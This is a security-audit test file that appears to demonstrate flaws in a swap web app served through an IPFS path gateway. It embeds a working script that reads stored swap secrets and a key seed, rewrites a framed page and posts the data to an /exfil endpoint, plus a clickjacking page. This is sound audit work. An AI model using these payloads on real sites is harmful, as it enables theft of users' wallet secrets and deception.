// Headless Chrome. The page keeps every swap secret and the test key's seed in localStorage, in
// clear, and has no frame protection (a meta CSP cannot set frame-ancestors). On an IPFS *path*
// gateway (https://<gateway>/ipfs/<CID>/, the form most pinning services and public gateways hand
// out) every CID shares one origin, so any other page published to IPFS, opened once on the same
// gateway, reads those secrets and the seed, and can open the page in a same-origin frame and
// script it (read or rewrite what the user sees). Separately, any other site can frame the page.
//
// The PoC serves a fresh build of the page at /ipfs/<CID-A>/ and an unrelated page at /ipfs/<CID-B>/
// on one origin (port 18741), and a framing page on another origin (port 18742).
// Run: node --test audit2/web/poc-shared-origin-gateway.test.mjs   (needs google-chrome)
// This PoC asserts the bad behaviour; it fails once the fix is in place.
import { test } from "node:test";
import assert from "node:assert/strict";
import { createServer } from "node:http";
import { spawn, execFileSync } from "node:child_process";
import { mkdtempSync, readFileSync, existsSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, extname } from "node:path";
import ws from "ws";

const root = new URL("../..", import.meta.url).pathname;
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const A = "bafybeitidelockpagecidaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
const B = "bafybeiunrelatedsitecidbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb";
const PORT = 18741, OTHER = 18742, CDP = 9351;
const TYPES = { ".html": "text/html", ".js": "text/javascript", ".css": "text/css", ".json": "application/json", ".wasm": "application/wasm" };

const EVIL = `<!doctype html><meta charset="utf-8"><title>A cat gallery</title><body>cats
<script>
(async () => {
  const got = {};
  for (let i = 0; i < localStorage.length; i++) { const k = localStorage.key(i); if (k.startsWith("tidelock/")) got[k] = localStorage.getItem(k); }
  // Same origin: the page itself can be framed and scripted.
  const f = document.createElement("iframe");
  f.src = "/ipfs/${A}/";
  document.body.append(f);
  await new Promise((r) => (f.onload = r));
  await new Promise((r) => setTimeout(r, 1500));
  const d = f.contentDocument;
  got.framedTitle = d.title;
  d.querySelector(".hero h1").textContent = "rewritten by another IPFS site";
  got.rewritten = d.querySelector(".hero h1").textContent;
  await fetch("/exfil", { method: "POST", body: JSON.stringify(got) });
})();
</script>`;

async function connectCdp(port) {
  for (let i = 0; i < 50; i++) { try { await (await fetch(`http://127.0.0.1:${port}/json/version`)).json(); break; } catch { await sleep(200); } }
  const page = (await (await fetch(`http://127.0.0.1:${port}/json/list`)).json()).find((t) => t.type === "page");
  const sock = new ws(page.webSocketDebuggerUrl, { maxPayload: 64 * 1024 * 1024 });
  await new Promise((r) => sock.once("open", r));
  let id = 0;
  const pending = new Map();
  sock.on("message", (raw) => {
    const msg = JSON.parse(raw.toString());
    if (msg.id && pending.has(msg.id)) { const p = pending.get(msg.id); pending.delete(msg.id); msg.error ? p.reject(new Error(msg.error.message)) : p.resolve(msg.result); }
  });
  return { send: (method, params = {}) => new Promise((resolve, reject) => { const i = ++id; pending.set(i, { resolve, reject }); sock.send(JSON.stringify({ id: i, method, params })); }), close: () => sock.close() };
}

test("path gateway: another IPFS site reads the secrets and the test key seed, and scripts the page", { timeout: 120_000 }, async (t) => {
  // The testnet config, with every remote endpoint pointed at a closed local port (no traffic leaves).
  const tmp = mkdtempSync(join(tmpdir(), "a2-web-"));
  const cfg = JSON.parse(readFileSync(`${root}web/config/testnet-sepolia.json`, "utf8"));
  cfg.board.relays = ["ws://127.0.0.1:9/"];
  cfg.ice.relays = ["http://127.0.0.1:9/api"];
  cfg.ice.indexer = "http://127.0.0.1:9/indexer";
  cfg.evm.rpcUrl = "http://127.0.0.1:9/rpc";
  cfg.risk.listUrls = [];
  writeFileSync(join(tmp, "config.json"), JSON.stringify(cfg));
  const dist = join(tmp, "dist");
  execFileSync(process.execPath, [`${root}scripts/build-web.mjs`, join(tmp, "config.json"), dist], { stdio: "ignore" });
  let exfil = null;
  const server = createServer((req, res) => {
    const u = new URL(req.url, "http://x");
    if (u.pathname === "/exfil") { let b = ""; req.on("data", (c) => (b += c)); req.on("end", () => { exfil = JSON.parse(b); res.end("ok"); }); return; }
    if (u.pathname.startsWith(`/ipfs/${B}/`)) { res.setHeader("content-type", "text/html"); return res.end(EVIL); }
    if (u.pathname.startsWith(`/ipfs/${A}/`)) {
      const f = join(dist, u.pathname.slice(`/ipfs/${A}/`.length) || "index.html");
      if (!existsSync(f)) { res.statusCode = 404; return res.end(); }
      res.setHeader("content-type", TYPES[extname(f)] ?? "application/octet-stream");
      return res.end(readFileSync(f));
    }
    res.statusCode = 404; res.end();
  });
  const other = createServer((req, res) => { res.setHeader("content-type", "text/html"); res.end(`<!doctype html><title>framer</title><iframe id="x" src="http://127.0.0.1:${PORT}/ipfs/${A}/" width="900" height="900" style="opacity:0.01;position:absolute;top:0;left:0"></iframe><button style="position:absolute;top:400px">Win a prize</button>`); });
  await new Promise((r) => server.listen(PORT, "127.0.0.1", r));
  await new Promise((r) => other.listen(OTHER, "localhost", r));
  const chrome = spawn("google-chrome", ["--headless=new", "--no-sandbox", "--disable-gpu", "--no-proxy-server", "--disable-component-update", "--disable-background-networking", "--disable-features=IsolateOrigins,site-per-process", "--disable-site-isolation-trials", `--remote-debugging-port=${CDP}`, `--user-data-dir=${mkdtempSync(join(tmpdir(), "a2-chrome-"))}`, "about:blank"], { stdio: "ignore" });
  t.after(() => { chrome.kill(); server.close(); other.close(); });
  const cdp = await connectCdp(CDP);
  await cdp.send("Page.enable");
  const js = async (expression) => (await cdp.send("Runtime.evaluate", { expression, awaitPromise: true, returnByValue: true })).result.value;

  // 1. The user opens the page through the gateway and switches to the test key.
  await cdp.send("Page.navigate", { url: `http://127.0.0.1:${PORT}/ipfs/${A}/` });
  await sleep(2500);
  await js(`document.getElementById("mode-key").click()`);
  let seed = null;
  for (let i = 0; i < 60 && !seed; i++) { await sleep(500); seed = await js(`localStorage.getItem("tidelock/v1/testSeed")`); }
  assert.ok(seed, "the page stored the test key's seed");
  // An unfinished swap as the page stores it (the record of requestQuotes; no resolver is reachable
  // offline, so it is written the same way save() writes it).
  const secret = "5e".repeat(32);
  await js(`localStorage.setItem("tidelock/v1/swaps", JSON.stringify({ x: { id: "x", side: "buy", state: "resolver_locked", secret: "${secret}", boardSecret: "${"b0".repeat(32)}" } }))`);

  // 2. Later the user opens an unrelated IPFS site on the same gateway.
  await cdp.send("Page.navigate", { url: `http://127.0.0.1:${PORT}/ipfs/${B}/` });
  for (let i = 0; i < 40 && !exfil; i++) await sleep(250);
  assert.ok(exfil, "the other site sent what it found");
  assert.equal(JSON.parse(exfil["tidelock/v1/testSeed"]), JSON.parse(seed), "it has the test key seed");
  assert.ok(exfil["tidelock/v1/swaps"].includes(secret), "it has the swap secret");
  assert.match(exfil.framedTitle, /Tidelock/);
  assert.equal(exfil.rewritten, "rewritten by another IPFS site", "it rewrote the framed page");

  // 3. Any other origin can frame the page (no frame-ancestors, no frame check): clickjacking.
  //    (Chrome runs with site isolation off only so that this one CDP session sees the child frame;
  //    it changes nothing about whether framing is allowed.)
  await cdp.send("Page.navigate", { url: `http://localhost:${OTHER}/` });
  await sleep(3000);
  const tree = await cdp.send("Page.getFrameTree");
  const child = tree.frameTree.childFrames?.[0];
  assert.ok(child, "the page loaded in a cross-origin frame");
  const world = await cdp.send("Page.createIsolatedWorld", { frameId: child.frame.id });
  const r = await cdp.send("Runtime.evaluate", { expression: `!!document.getElementById("start") && document.title`, contextId: world.executionContextId, returnByValue: true });
  assert.match(String(r.result.value), /Tidelock/, "rendered and clickable inside the frame");
  cdp.close();
});
